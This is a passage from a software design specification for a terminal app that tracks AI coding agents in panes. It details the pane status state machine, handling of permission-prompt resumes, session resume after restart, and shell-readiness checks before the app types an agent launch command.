  plain-terminal commands are going, logs it, and retries on every "Restart Socket
  Server"; a configured `tcp-port` is salvaged with a standalone TCP bind
  (`compose.ts:784-795`).
- The **run-dir control socket** `daemon-v<N>.sock` (`packages/daemon/src/lifecycle/rundir.ts`),
  the daemon's own, always carries a TCP listener too: the configured `tcp-port` when the
  compat path is the run-dir path, an ephemeral loopback port otherwise. A busy run-dir
  socket is fatal (a daemon of this protocol is already running). It binds before the
  restored panes spawn because every pane's env embeds this listener as
  `KELPI_SOCKET=tcp:<host>:<port>`, so hooks firing inside a pane reach *this* daemon
  even while the compat socket is degraded. `tcp:` is the only `KELPI_SOCKET` form the
  CLI honours; anything else falls back to `/tmp/kelpi.sock` silently.

`/tmp/nex.sock` belongs to the legacy app and is never dialed by this CLI; the two run
side by side with nothing shared (`kelpid import` is the bridge).

---

## 5. The pane agent state machine

The machine is `packages/core/src/agent/machine.ts`, dispatched through
`packages/daemon/src/store/reducers/agent.ts`.

All transitions target "the pane wherever it lives" — the visible layout **or** the
parked lane (panes hidden by `kelpi open --here` keep live PTYs and agents). Events
for a pane id that no workspace contains are silently ignored (no effects at all).
Routing is by pane id across *all* workspaces, never just the active one.

Let `now` = current time.

### 5.1 `agentStarted(paneID, agent)`

Pre-step (done at the routing layer, before the pane mutation): if the pane's status
is already `running`, the previous `stop` was missed (e.g. user interrupted the
agent) — reset the status to `idle` first so the "fresh run" check below sees a
clean transition and restarts the elapsed clock.

Then mutate the pane:

```
if status != running: agentStartedAt = now   // fresh run only — repeated start
                                             // pings within one run must not
                                             // reset the elapsed clock
if agentKind != null and agentKind != agent:
    agentSessionID = null
    pendingCodexSessionID = null
    agentProfileName = null
status = running
agentKind = agent
backgroundTaskCount = 0                      // a fresh turn supersedes any
                                             // background snapshot from before
```

Side effects: refresh external indicators (§8), persist.

(Note: because of the pre-step reset, a `start` while already running *does* reset
the clock — that is intended: it is a new run whose stop was missed.)

### 5.2 `agentStopped(paneID, backgroundTaskCount)`

```
pane.backgroundTaskCount = backgroundTaskCount
if backgroundTaskCount > 0:
    // Turn ended but background shells/subagents still running: keep the
    // pane running so it doesn't falsely read "waiting". Forcing running
    // (not leaving as-is) makes the repeat Stops that fire as each
    // background unit completes idempotent no-ops.
    if status != running: agentStartedAt = now
    status = running
else:
    status = waitingForInput
```

Side effects: refresh external indicators, persist, and the notification/bounce
logic in §7.1.

Self-recovery: background work finishing re-invokes the agent → `UserPromptSubmit`
→ `start` (resets count to 0) → the next `Stop` arrives with an empty array.

### 5.3 `notification(paneID, title, body, backgroundTaskCount, notificationType?, sessionID?, promptKey?)`

State-wise, routed **through the same `agentStopped` transition** (§5.2) so the
background-aware rule applies identically. Additionally posts the agent's own
message as a desktop notification per §7.2.

`notificationType` is Claude's `notification_type`, absent from an older CLI and from Codex
(`packages/core/src/agent/machine.ts:248-288`). The type names are the Claude Code hooks
reference's ("Notification"):

- **`permission_prompt`, `elicitation_dialog`, `elicitation_url_dialog`, or no type** take the
  transition above and arm a `resume` for `sessionID` (#483, §5.11;
  `ARMING_NOTIFICATION_TYPES`, `machine.ts:55-59`). Absent arms because it is either an older
  CLI or Codex, whose only notification is its PermissionRequest; a Codex line also carries
  `promptKey`, the prompt it opens.
- **Types that wait on nobody** (`NON_WAITING_NOTIFICATION_TYPES`, `machine.ts:69-77`):
  `auth_success`, `auth_storage_failure`, `elicitation_complete`, `elicitation_response`,
  `agent_completed`, `quota_auto_resume_fired`, `plugin_notification`. A sign-in finished, an
  elicitation was answered, a background session in agent view finished, a usage-limit wait
  ended by carrying on, a mod spoke. They post as usual (§7.2) and change nothing else: no
  status (a running pane stays running), no persist, no arming.
- **`idle_prompt` on a pane that is not `running`** (#472) changes nothing: no status, no
  persist, no indicator refresh. Claude sends it about 60 s after a turn ended, so it
  describes a state the `Stop` already applied, or one the user already acknowledged: it must
  never raise an `idle` pane back to `waitingForInput`. It only reminds: a pending
  notification only when the pane is `waitingForInput` and no banner went out for it since it
  last entered running (§5.11, §7.2).
- **`idle_prompt` on a `running` pane** means the turn's `Stop` was missed, so it is the
  turn's end and takes the transition above, as before; it closes the turn like a `Stop`.
- **Every other type** (`agent_needs_input`, `quota_auto_resume_stale`,
  `quota_auto_resume_disabled`, and any type added later) takes the transition above, as
  every notification did before #472, and leaves the turn memory as it was. Those three do
  leave the user something to answer.

### 5.4 `agentError(paneID, message)`

```
status = waitingForInput
backgroundTaskCount = 0
```

There is no distinct "error" pane status — errors surface as waiting-for-input plus
an always-fired desktop notification (§7.3).

Claude's `StopFailure` hook is the one installed source: a turn that ends on an API error
fires it instead of `Stop`, wired to `kelpi event error`, which sends Claude's own last line
("API Error: Rate limit reached"), else the error's details, else a readable name for its
`error` type as the `message` (`stopFailureMessage`, `packages/cli/src/commands/event.ts`).
Like any `agentError` it disarms a pending resume (§5.11).

### 5.5 `sessionStarted(paneID, sessionID, agent, profileName?)`

```
agentSessionID = sessionID
pendingCodexSessionID = null
agentKind = agent
if profileName is present and non-blank: agentProfileName = profileName
                           // absent/blank (older CLI) keeps the last-known value
backgroundTaskCount = 0    // a brand-new session carries no inherited background
                           // work; also bounds a stuck running state — if the
                           // final empty Stop was dropped, the count can't pin
                           // the pane past the next session start
```

Does **not** touch `status` or `agentStartedAt`.

### 5.6 `sessionEnded(paneID, sessionID)`

```
if (agentSessionID ?? pendingCodexSessionID) == sessionID:
    agentSessionID = null
    pendingCodexSessionID = null
    agentProfileName = null
```

The match guard is essential: `/clear` and compaction fire SessionEnd(old) alongside
SessionStart(new), and the messages can arrive in **either order** — the guard keeps
the live session tracked regardless. The profile is cleared beside the id it traveled
with: once the session it described is gone there is nothing to resume under it, and
a survivor would pin the pane to a stale profile after a deliberate workspace switch
(an older CLI never reports a new one, so "keep last-known" would hold the stale name
forever). Explicitly persists (so a stale id can't be resumed on next launch — issue
#178). Does not touch `status`, `agentKind`, or `backgroundTaskCount`.

### 5.7 Manual status override (`setPaneStatus(paneID, status)`)

User-facing entry point: the pane header's context menu → "Status" submenu with
Idle / Running / Awaiting Input (shell panes only). Behavior:

- Resolve the owning workspace by pane id (works for background workspaces).
- **Guard: only shell panes.** A dispatch for a non-shell or unknown pane is a
  complete no-op (no effects).
- Mutation:

```
if status == running and pane.status != running: agentStartedAt = now
pane.status = status
pane.backgroundTaskCount = 0   // manual override takes control; a stale
                               // "N running" must not linger
```

- Side effects: refresh external indicators + persist.
- It **disarms a pending resume and closes the open prompts** (§5.11): the user took the
  status over, and a tool result landing afterwards must not undo the choice (Idle on a prompt
  they abandoned, say). The WS
  verb runs it through the same turn memory the hook handlers keep
  (`packages/daemon/src/ws/sync.ts:919-945`). A non-shell pane is still a total no-op.
- A manual override does **not** survive relaunch (§6.1 resets all non-idle
  statuses on load).

### 5.8 Focus-driven acknowledgment (`clearPaneStatus`)

When the user focuses a pane (clicks into its surface), and also when the app
becomes active with a focused pane, the client schedules a **600 ms** timer
(cancelling any previously scheduled one — one timer app-wide, latest wins):

- Skip scheduling entirely if the pane's status is already `idle`.
- When the timer fires (not cancelled): dispatch `clearPaneStatus(paneID)`:

```
if pane.status == waitingForInput: pane.status = idle
```

- **Only** `waitingForInput` is cleared — never clobber `running` if the agent
  started again during the 600 ms window.
- It leaves the turn memory alone (§5.11): clicking into the pane is how the user answers a
  permission prompt, so the resume the prompt armed must survive the clear, and the approved
  tool's `resume` takes the pane from `idle` back to `running`.
- Side effects: persist and refresh external indicators. The `idle` transition also
  takes the pane out of the waiting set, which is what closes the Electron shell's
  native `kelpi-<paneID>` toast (§7.5); the browser client's own toast was already
  dropped at focus time, before this timer fired.

The 600 ms delay exists so that briefly clicking through panes doesn't instantly
swallow "waiting" badges, and so the user visibly sees what they're acknowledging.

Client-side the timer is `useFocusDwell` (`packages/client/src/grid/FocusRing.tsx:65-84`);
the mutation is the daemon's `clear-pane-status` verb
(`packages/daemon/src/ws/sync.ts:705-724`, `packages/core/src/agent/machine.ts:403-418`).
Two refinements to the triggers above:

- The effect is keyed on the focused pane's id and the activation gate below, **not** on
  its status, which is only read when the timer is armed. A focused pane whose status
  flips with no focus event (an agent's `stop` while the user sits in it, or the §5.7
  override) waits for the next focus or activation, as in the Swift, where
  `scheduleClearStatus` runs only from those two events. Keying it on status armed the
  timer on the override itself, so Status ▸ Awaiting Input cleared itself 600 ms later
  (#108). The callback is held in a ref, so a parent re-render cannot restart the
  countdown.
- The timer is **gated on the app being active**: the Electron shell reports window
  focus/blur to the daemon (`packages/shell/src/main.ts:556-570`), the client derives
  `isAppActive` (window active AND document visible,
  `packages/client/src/state/activation.ts:61`) and passes it as `enabled`
  (`packages/client/src/grid/PaneGrid.tsx:553-562`). A blur tears the pending clear
  down and the next focus schedules a fresh 600 ms, so a `stop` that lands while nobody
  is looking cannot clear its own "awaiting input" badge 600 ms later.

### 5.9 Status color / display summary

| Status            | Header badge (right-aligned in pane header)             | Footer/status colors (light / dark defaults) |
| ----------------- | ------------------------------------------------------- | -------------------------------------------- |
| `running`         | `"<kind> · <elapsed>"` + optional `"· N running"` in amber (`activeAgent`: `#A97C17` / `#D3A329`) on a 14%-opacity amber pill | running dot: `#4FA46B` / `#5FBE89` |
| `waitingForInput` | `"awaiting input"` in blue (`statusWaiting`: `#5E8AC4` / `#6F9BD8`) on a 14% pill | waiting dot: same blue |
| `idle`            | no badge                                                | inactive: `#9A9A96` / `#8A8A92` |

These colors are user-overridable chrome theme tokens; the tray icon and menu are
pushed the *resolved* colors so all surfaces agree (`packages/shell/src/icon.ts`).

### 5.10 Workspace status (Kelpi addition)

The sidebar row menu's **Status ▸** sets the pane vocabulary (Idle / Running / Awaiting
Input) on a whole workspace by hand, as a reminder to come back to it. It is the §5.7
override and the §5.8 acknowledgment, addressed to a workspace instead of a pane:

- **State.** `WorkspaceState.status`, default `idle`, carried on the `workspace-upserted`
  envelope. Persisted (`workspace.status`, migration `v27_workspace_status`,
  persistence.md §2.1) and **not** reset by §6.1: it describes no PTY, so a restart has
  nothing to invalidate.
- **Set.** The WS-only `set-workspace-status {workspace_id, status}` dispatches
  `set-workspace-status`, which stores the status as given. Any workspace, any status; an
  unknown workspace or status is an error reply.
- **Clear.** `clear-workspace-status {workspace_id}` dispatches `clear-workspace-status`:
  `waitingForInput` becomes `idle`, anything else is untouched (the §5.8 rule). The client
  sends it from the same `useFocusDwell` timer as §5.8, keyed on the window's active workspace
  rather than its focused pane (`packages/client/src/App.tsx`): 600 ms after a switch to the
  workspace or an activation with it showing, never on the status change itself (so
  Awaiting Input set on the workspace the user is in stays until they leave and come back),
  and only while this window shows it (not while a remote daemon's workspace is selected, nor
  on the phone's host list).
- **Display.** The status counts into the sidebar's `agentCounts` as one more pane would, so
  the avatar's status dot, a collapsed parent's rollup, a collapsed group's dot and the
  phone's host summary and header dot show it exactly as they show a waiting or running
  agent. Nothing else reads it: no pane header badge, footer count, dock badge, tray,
  notification or quit/delete gate.
- **Scope.** The single-row menu on the primary daemon only: the bulk menu, remote daemon
  rows, the CLI and the plugin SDK have no spelling for it yet.

### 5.11 Turn memory and `agentResumed(paneID, sessionID?, promptKey?)` (#472, #483)

Approving a permission prompt fires no `UserPromptSubmit`, so before #483 nothing moved a pane
back from `waitingForInput` (or from `idle`, once the focus dwell cleared it) until the turn's
`Stop`, while the agent visibly ran. `resume`, wired to the tool-result hooks (§2.1, §2.2),
closes that gap, and a per-pane **turn memory** keeps it from doing anything else.

The memory is `{ resumeArmed: { sessionID } | null, pendingPrompts: string[], bannerSinceRun }`
(`AgentTurnMemory`, `packages/core/src/agent/types.ts`). The daemon keeps it beside the store,
not on the pane record, one per pane that has a non-empty one
(`packages/daemon/src/handlers/app/agent-turns.ts`). It is transient: never persisted, never
sent to a client (so a `resume` that changes nothing sends no delta), and a daemon restart
starts every pane empty. It is forgotten when its pane is in no workspace any more, after a
`pane-removed` or a `workspace-removed` (deleting a workspace emits only the latter;
`packages/daemon/src/boot/compose.ts:1274-1288`), and when the pane's shell is respawned
(`:2158`). The machine takes it in its context and returns the next one, so every rule below
is in `packages/core/src/agent/machine.ts`; the hook handlers and the WS status verbs both apply
events through `dispatchAgentEvent`, which previews, dispatches the same transition with the
same memory, and stores the result. Beside the memory, and outside the machine, `AgentTurns`
also keeps what the pane's latest permission request asks, as one sentence, for as long as that
prompt is open: the phone push's body (§7.8).

**The prompt identity.** A subagent's or teammate's hooks carry the parent's `session_id` (plus
an `agent_id`), and so do the main agent's parallel tool calls, so a session cannot say which
prompt a tool result answers. The prompt is named instead by what Claude's PermissionRequest
and its PostToolUse / PostToolUseFailure both carry: `agent_id` (absent on the main thread),
`tool_name` and `tool_input`. PermissionRequest has no `tool_use_id`, so that cannot be used.
`agentPromptKey` (`packages/protocol/src/agent-prompt.ts`) canonicalizes the input (object keys
sorted) and hashes the three with 64-bit FNV-1a; the CLI and the daemon share it, and only the
key travels on a `resume` (with the agent and the tool beside it), never the input.

Codex uses the same three fields, with the Bash description excluded as described in §2.2.
Different commands have distinct keys. Two concurrent calls from the same agent with identical
remaining inputs share a key because the approval lacks a `tool_use_id` to distinguish them.
The Codex cases are in `packages/cli/src/commands/event.test.ts`. The Claude hook pairs are in
`packages/cli/tests/fixtures/hook-payloads/prompt-pairs.json`.

**`pendingPrompts`**, the prompts open in this turn, oldest first, at most 32. A Claude prompt
opens when its `permission-request` reaches the daemon, before the provider is asked, so a
parallel tool's result cannot slip in during the decision
(`packages/daemon/src/handlers/app/permissions.ts:126-131`). When the provider then allows or
denies it, and the CLI is still there to pass that on, no prompt is shown and it closes again
(`:151-155`); an abstain leaves it open. A Codex prompt opens from the `notification` its
PermissionRequest sends, which carries the key. All of them close on `start`, `stop`, `error`,
`session-end`, a `session-start` that replaces the bound session, an `idle_prompt` that ends a
running turn, and a manual status override; an answering resume removes its own.

**`resumeArmed`.** Armed by a `notification` whose type is `permission_prompt`,
`elicitation_dialog`, `elicitation_url_dialog` or absent, for the line's own `session_id`
(`notificationArmsResume`, `machine.ts:83-85`). A line with no session of its own (a plugin's
`agents.notify`, a manual `kelpi event notification`) keeps the session already armed, or arms
for none, so it cannot strand the resume a hook's prompt is waiting for. Disarmed on the same
events that close the prompts, and by an applied resume. Kept by the focus dwell's
`clearPaneStatus` (§5.8), by any other notification type, and by every hook line's §4.2
dual-fire, which re-binds the session already bound (a `session-start` only counts as a new
session when another one was bound: `machine.ts:331-360`). A non-shell `setPaneStatus` is a
total no-op and keeps it too.

**`agentResumed`** (`machine.ts:289-312`). A resume carries its `prompt_key` and, beside it, the
result's `agent_id` (absent on the main thread) and `tool_name`.

1. **Which prompt it answers** (`answeredPrompt`, `machine.ts:114-133`): the open prompt with the
   exact key. Failing that, and only for a tool in `INPUT_CHANGING_TOOLS` (`machine.ts:106-113`),
   the **oldest** open prompt of the same agent and tool. Those are the tools whose input Claude
   itself changes between the prompt and the result: AskUserQuestion's result adds the `answers`,
   ExitPlanMode's the plan and its file. The oldest, because one agent's prompts are answered in
   the order they were asked. The fallback is not open to every tool, because then a parallel
   call that never prompted (an allowed `npm test` finishing beside a prompted `rm`) would answer
   the open prompt and mark the pane running while it is still on screen. If nothing matches
   (another agent's tool, a parallel call, a prompt the daemon never saw, an input another hook
   rewrote with `updatedInput` or PreToolUse, or a resume naming no tool) the resume is ignored
   entirely, which fails safe to the pane waiting until the turn's Stop. Kelpi's own provider
   never returns `updatedInput`.
2. **What it closes** (`afterAnswer`, `machine.ts:135-144`): the answered prompt, and every
   prompt the **same agent** asked before it. An agent that carried on past a prompt was never
   going to report it: a background subagent's prompt declined with Esc (the tool is denied and
   the subagent goes on), a PermissionRequest for an auto-deny, a declined Codex approval. Kept,
   such a prompt would hold the pane waiting for the rest of the turn. Other agents' prompts
   stay open.
3. **Whether the pane runs.** Only when **no prompt is left open**, the pane is armed, it is not
   running, and the resume's `session_id` equals the armed one (absent matches only an arming
   line that carried none):

```
status = running            // agentStartedAt and backgroundTaskCount are KEPT:
                            // it is the same turn, not a new one
resumeArmed = null          // one prompt, one resume
```

with the usual effects (persist, refresh indicators) and no notification. Otherwise it changes no
status; only the closed prompts are gone, so a prompt answered before its notification ever armed
the pane does not block a later one. A `start` in its place would restart the elapsed clock and
zero the background count on every tool call, and plugins would see each one as a new turn.

What fails safe, to the pane waiting until the turn's `Stop` (the behavior before #483):

- **A prompt the daemon never saw**, when nothing else is open: an MCP tool that needed no
  permission and then opened an elicitation, a sandboxed command's network-request prompt, or an
  install without the `PermissionRequest` hook. No resume can answer it.
- **A stale prompt of an agent that never asks again.** A subagent whose prompt was declined and
  which then finishes without another prompt leaves that prompt open, so later resumes of other
  agents cannot empty the set. The turn's `Stop` (or the next `start`) clears it.
- **A late or lost resume.** An async resume that loses the race to the `Stop` finds the turn
  closed; one that cannot reach the daemon at once is dropped (§3).

**Known limitation (not fixed).** A prompt with no PermissionRequest can still *arm* the pane:
a sandboxed command's network-request prompt and an MCP elicitation post a `permission_prompt`
or `elicitation_*` notification, and so does a prompt whose `permission-request` failed to reach
the daemon. If an earlier prompt was approved before its own notification fired and its tool is
still running, that tool's result then answers its pending entry, empties the set and marks the
pane running while the unrecorded prompt is still on screen. It lasts until that prompt is
answered and the turn goes on, or until its next notification; it needs two prompts within
seconds, the first approved quickly.

It publishes no `agent.event` (§7.7) and never dual-fires (§4.2). It fires when the approved
tool *finishes*, so an approved long command reads "awaiting input" (or idle) until it does.

**`bannerSinceRun`** (#472). Set by the daemon, not the machine, when it broadcasts a
`stop`, `notification` or `error` banner that a window can show, about a pane the event left
`waitingForInput` (`packages/daemon/src/handlers/app/events.ts:85-90`): one the §7 matrix
suppressed because the user was looking does not count, nor does a muted workspace's (§7.6), nor
one posted while the pane runs (a sign-in notice, a prompt during background work). Cleared
whenever the pane enters `running` (`turnAfter`, `machine.ts:176-189`): a `start`, an applied
resume, a background-work `stop` on a pane that was not running, a manual Running. It is what
lets `idle_prompt` remind exactly once about a turn nobody was shown a banner for (§5.3, §7.2).

---

## 6. Session binding, restart reset, and resume

### 6.1 On state load (app/daemon start, after reading the DB)

Order matters:

1. **Capture resume tuples first**. Use `agentSessionID`, falling back to
   `pendingCodexSessionID` for Codex. For each session record
   `(paneID, sessionID, kind = agentKind ?? "claude", profile = agentProfileName)`.
   Any pane with a session id is resumable regardless of its current status.
2. **Clear** every pane's `agentSessionID` in memory and reset every non-idle
   `status` to `idle`. Keep a valid Codex id in `pendingCodexSessionID`. If the terminal host
   kept the shell alive, adoption restores its state and skips the spawn and
   resume below (terminal-host.md §7).
   `agentKind` and `agentProfileName` are **deliberately NOT cleared** — they are
   last-known values and the resume tuples above depend on capturing them before
   any clearing.
3. Create the PTY surfaces for all shell panes (with workspace-profile env, so a
   resumed agent lands on the right account) — **except** a pane whose resume tuple
   recorded a non-null `profile` AND whose session id passes the safety allowlist
   (i.e. a resume command will actually be typed in step 4): that pane spawns with
   the **recorded profile's** env instead, so the resumed agent lands in the
   environment the session was launched under even if the workspace's assignment
   changed since. A tuple whose id fails the allowlist gets a fresh shell, and a
   fresh shell belongs to the workspace's current assignment. Note the recorded
   profile becomes the PTY's environment: sessions started later in that same pane
   inherit it (and re-report it), which is correct — their transcripts live under
   that profile's config dir. The pane rejoins the workspace's assignment when its
   tracked session ends (§5.6/§6.3) or the pane is closed.
   A pane the geometry cache has never seen (a fresh install, or a state file that
   outlived its cache) is not born at 80×24: `spawnRestoredPanes` hands it to the spawn
   gate (`deps.spawn.deferSpawn`, `packages/daemon/src/boot/resume.ts:184-195`) to be
   spawned on the first client geometry report, and still counts it as spawned. The
   gate declines when no client is there to report, and the pane then spawns
   immediately as before.
4. At spawn, `ShellResumes` schedules each resume after a **2 second** delay.
   Typing in the pane during this delay cancels its resume and clears its pending
   id. A replacement terminal supersedes its predecessor's attempt. Only send a
   valid command and Enter to an idle foreground shell whose agent and session
   still match. A slow login or a rejected write leaves the Codex id pending.
5. **Persist after** the attempts finish so a crash during startup leaves the
   previous ids on disk. Codex 0.179 can wait until the first prompt to send
   `SessionStart`. The pending id survives another cold start and counts for
   delete warnings. Only a hook confirms the live session and enables Chat.
   A failed launch therefore leaves the pane in Terminal.

### 6.2 Close/reopen ("reopen closed pane")

Closing a pane captures the live or pending session id, `agentKind`, and
`agentProfileName`. Reopening (`reopen-closed-pane`, `packages/daemon/src/ws/panes.ts`;
a stack of up to 10, LIFO):

- Recreates the pane (new UUID) carrying over `agentKind`. Its `agentSessionID`
  starts null. The Codex retry id is available immediately, even if the user
  closes the pane again before the delay expires. §6.1 steps 4–5 apply.
- For shell panes only: spawn the surface — with the **snapshot's recorded profile
  env** when a resume command will actually be typed (session id present and passes
  the allowlist) and the snapshot recorded a non-null profile; with the workspace's
  profile env otherwise — and if the snapshot has a session id, sleep 2 s and type
  `(<snapshot.agentKind ?? "claude">).resumeCommand(sessionID)` into the PTY —
  skipping if null (unsafe id).

### 6.3 Session-end (issue #178 contract)

A Claude Code SessionEnd hook clears the pane's tracked session id — and the
`agentProfileName` recorded beside it (§5.6) — **only when it still matches the
ending session** and immediately persists — so an exited agent session is not
`--resume`d on next launch. Kelpi installs no Codex SessionEnd, so Codex ids (and their
recorded profiles) persist until overwritten (documented limitation: a codex pane
resumed under a recorded profile keeps it until a new session overwrites it or the
pane is closed).

### 6.4 On-demand restart (`restart-pane-agent`)

A client can ask the daemon to type a pane's resume command right now, without a
relaunch or a reopen: the WS-only `restart-pane-agent` verb
(`packages/daemon/src/ws/sync.ts:908`, channel in `packages/daemon/src/ws/agents.ts:33-57`),
wrapped as `commands.restartPaneAgent` on the client
(`packages/client/src/connection/commands.ts:848-850`) and reachable as
`PaneActions.onRestartAgent`. Behavior:

- Finds the pane in either lane (visible or parked). Refuses, with an error reply, a
  non-shell pane, a pane with no `agentSessionID`, an id that fails the safety allowlist
  (`resumeCommand` returns null), or a pane with no live PTY.
- Otherwise types `(agentKind ?? "claude").resumeCommand(agentSessionID)`
  (`claude --resume <id>` / `codex resume <id>`) into the PTY the same way the boot-time
  resume does (command text + Enter) and replies
  `{ok, pane_id, workspace_id, agent, command}`.
- **No store mutation**: no status is forced and no session id is cleared; the agent's
  own hooks report what happens next, exactly as after a boot-time resume.
- There is deliberately no pane-header button for it (a one-click restart of a live
  agent sitting between Split Down and Close is a mis-click nobody asked for;
  `packages/client/src/grid/PaneHeader.tsx:1000-1006`). The verb stays reachable for any
  client or a later context-menu item.

### 6.5 Launch on create (`workspace-create` `start_agent`)

A `workspace-create` can ask for an agent in the new workspace's first pane (`start_agent`,
`agent_prompt`, `send_prompt`; wire contract in wire-protocol.md §6.3). The create handler checks
the fields and writes the prompt to a file before anything is created (socket-handlers.md §6.2,
"Starting an agent"), then hands the first pane to the daemon's **launcher**
(`packages/daemon/src/agent-launch/launcher.ts`) the moment that pane's PTY spawn has been asked
for. The launcher types the launch line once the shell is at its prompt and, for a prefill, pastes
the prompt once the agent is ready for it. The rules it applies are pure functions in
`packages/core/src/agent/launch.ts` (what to type, which shell signal to wait for, the readiness
predicate); the launcher owns the clock, the PTY, the terminal state and the store.

Nothing here is persisted. One launch per pane, held in memory from the create until its outcome,
which is reported as exactly one `agent-launch` frame (or none, if the daemon crashes first).

#### 6.5.1 State machine

```
start ──► awaiting-shell ──(line typed)──┬──► launched          no prompt
            │                            ├──► sent              send mode
            │                            └──► awaiting-agent ──┬──► prefilled
            │                                                  └──► fallback(reason)
            └──► failed(reason)          (the line was never typed)
```

**awaiting-shell.** Nothing is written into the pane before it has produced output: a write
would force a spawn the spawn gate is holding for the client's geometry
(`packages/daemon/src/pty/spawn-gate.ts`), so the shell would be born at 80x24. Once the pane has
printed, the launcher reads which shell it is running (`KelpiPtyManager.shell`, the program the
manager spawned, so a profile's `SHELL` and the `/bin/sh` fallback both count) and whether the
daemon started it with its zsh integration (`shellGetsIntegration`,
`packages/daemon/src/pty/shell-integration.ts`), and waits for
`agentShellReadySignal(shell, integrated)`:

- **zsh under Kelpi's integration**: the integration's first OSC 7 report, THEN a fresh
  `CSI ? 2004 h` (DECSET bracketed paste) written after it, with 2004 on. The integration reports
  from `precmd`, which runs right before the first real prompt, after every rc file; zle writes
  `CSI ? 2004 h` 1-3 ms later, as it starts reading. 2004 alone is not enough here:
  Powerlevel10k's instant prompt turns it on ~25 ms into startup while `.zshrc` still has ~480 ms
  to run (measured 2026-10-07), and a line typed then lands in whatever the rc file does next (it
  reached the shell in that run only because p10k buffers input; an rc file that reads the
  terminal after the instant prompt would eat it). Nor is the report with 2004 merely ON: the
  instant prompt has latched it, so that holds the moment the report lands, while the terminal is
  still in cooked mode with echo on until zle starts, and a line typed in that gap is echoed raw
  above the prompt (`^[[200~codex "$(command cat '…') "^[[201~`, 6 of 19 instant-prompt panes in
  a 2026-10-07 run; the command still ran). So the launcher waits for zle's own DECSET: the parser
  counts every `CSI ? 2004 h`, a repeat of a mode already on included
  (`TerminalStateServiceImpl.bracketedPasteSets`, which `onModesChange` cannot report since no mode
  changes), the launcher reads the count while the parser is AT the report, and the line goes once
  it has grown. A zsh that never writes that DECSET is held `AGENT_SHELL_PASTE_EDGE_MS` after the
  report, not until the cap. The integration's `chpwd` report stays quiet until the first
  `precmd`, so a `cd` in an rc file is not an early report, and the 2004 half guards against any
  other OSC 7 writer an rc file sources. Reports reach the launcher from the terminal state's OSC 7
  parser (`onDirectoryChange` in `packages/daemon/src/boot/compose.ts`,
  `AgentLauncher.shellReported`).
- **zsh without it** (`KELPID_SHELL_INTEGRATION=0`, a `:memory:` daemon, a failed install), and
  **fish**: bracketed paste turning on, which their line editors do as they start reading. Only
  that: their startup often prints and pauses before the prompt (p10k's instant prompt, nvm,
  conda), so a quiet spell proves nothing. (Under an instant prompt such a zsh gets the line
  early, as above.)
- **every other shell**: 2004 turning on (bash 5.1+), or `AGENT_SHELL_SETTLE_MS` with no output
  since the LAST output (bash 3.2, sh, dash, ksh never turn 2004 on).
- **any**: `AGENT_SHELL_READY_CAP_MS` after the first output with no signal, the launcher asks the
  OS, fresh, whether the shell is the terminal's foreground process group (the same check as the
  paste's, below). The shell in front: the line is typed. Anything else in front (an rc file that
  ran `tmux attach`, an `ssh-add` passphrase prompt, a login menu) or a check that cannot answer:
  `failed` (`timeout`), nothing typed, since that program would take the line as its own input.
  The check cannot see a shell BUILTIN reading the terminal (an rc file's `read -q "?Update
  now?"`), which runs in the shell's own process group: such a builtin gets the line.

2004 is read from the terminal state after the chunk that set it has been parsed (the
`onModesChange` fan-out in `packages/daemon/src/boot/compose.ts`, and a check after `flush` on
every output chunk). Ends early with `failed`:

| reason | when |
|---|---|
| `timeout` | the pane printed nothing for `AGENT_FIRST_OUTPUT_TIMEOUT_MS` after the create (a shell that has said nothing is not one the launcher knows to be at a prompt), or at `AGENT_SHELL_READY_CAP_MS` something other than the shell had the terminal |
| `user-typed` | someone typed into the pane first; the launch line would be appended to their input |
| `pane-exited` | the pane exited or was closed (see "A pane that goes away" below) |
| `unsupported-shell` | send mode in a shell outside `SEND_MODE_SHELLS` (zsh, bash, sh, dash, ksh, fish); a plain launch or a prefill types no shell syntax and works in any shell |
| `daemon-stopping` | the daemon stopped or handed off |

**Typing the line.** Immediately before it, the launcher checks the pane is still in the store
AND `pty.has(pane)`. The command is `agentLaunchCommand(kind, agent-<kind>-command)` read from
Settings at that moment, so an edit governs a launch already waiting. Send mode types
`sendModeCommandLine(command, promptFile, prompt)`, i.e. `<command>[ --] "$(command cat
'<prompt file>') "`. The space before the closing quote makes the argument end in a space, so it
can never EQUAL a bare word: a prompt that reads `logout`, `update`, `review` or `a` would
otherwise run the agent's subcommand of that name (`codex logout`, `claude update`, `codex a` for
apply), because argument parsers match subcommands by exact name (or by prefix, which a trailing
space defeats too), and `--` alone ends options, not every parser's subcommand matching. The
agent receives the prompt with one trailing space. `--` is added when the prompt starts with `-`.
The line goes through `TerminalInput.sendText(pane, line, { bare: false })` (framed as a paste if
the shell has 2004 on, then Enter as its own keystroke, never mirrored to sync siblings) on the
PTY manager that does NOT report input (so the launcher's own keystrokes are not "someone
typing"). That Enter, which runs the launch line in the shell, is the only Enter the launcher
ever sends. With no prompt the outcome is `launched`; in send mode, `sent`.

**awaiting-agent** (prefill only). `launchedAt` is the moment the line was typed, and the
`AGENT_READY_TIMEOUT_MS` budget runs from there. The readiness predicate (`AgentReadiness`,
default `defaultAgentReadiness`; injectable, so a test or a later agent version can replace it) is
asked again on every output chunk (after the terminal state has parsed it, so the screen it reads
is current), every mode change, every change to the pane's agent session in the store, every
keystroke, every `recheckInMs` it asks for, and in any case every `AGENT_FOREGROUND_POLL_MS`
(`AGENT_DIALOG_POLL_MS` while paused at a trust dialog): a foreground answer can be taken while a
short-lived child holds the terminal (zsh forks before it finds that a command does not exist), and
the shell's prompt after it may be the last output the pane ever produces. The chunks between two
polls share the foreground answer the earlier one took (`AGENT_FOREGROUND_REUSE_MS`, equal to the
poll), so a waiting launch costs at most one `ps` per poll on macOS, and the reader batches the
asks of every launch made in one turn of the event loop into one `ps -p a,b,c`
(`packages/daemon/src/pty/foreground.ts`). Its answer:

- `ready`: the hard rule below, then the paste;
- `abandon`: `fallback` with that reason (`user-typed`, `agent-exited`);
- `waiting`: keep waiting. `waiting: 'stable'` sets `holdingSince` on the first such answer and any
  other answer clears it; `trustDialog` pauses the budget, any other answer resumes it.

A predicate that throws is `fallback` (`predicate-error`).

**The hard rule (R1).** A prompt is never pasted into a shell. Immediately before the paste the
launcher asks the OS again, FRESH, whether the shell is the terminal's foreground process group
(`packages/daemon/src/pty/foreground.ts`: `ps -o pid=,tpgid=,pgid=` on macOS, `/proc/<pid>/stat` on
Linux, against the pane's shell pid, bounded to `FOREGROUND_CHECK_TIMEOUT_MS`). The shell in front
is `fallback` (`agent-exited`), a check that cannot answer is `fallback` (`predicate-error`), and
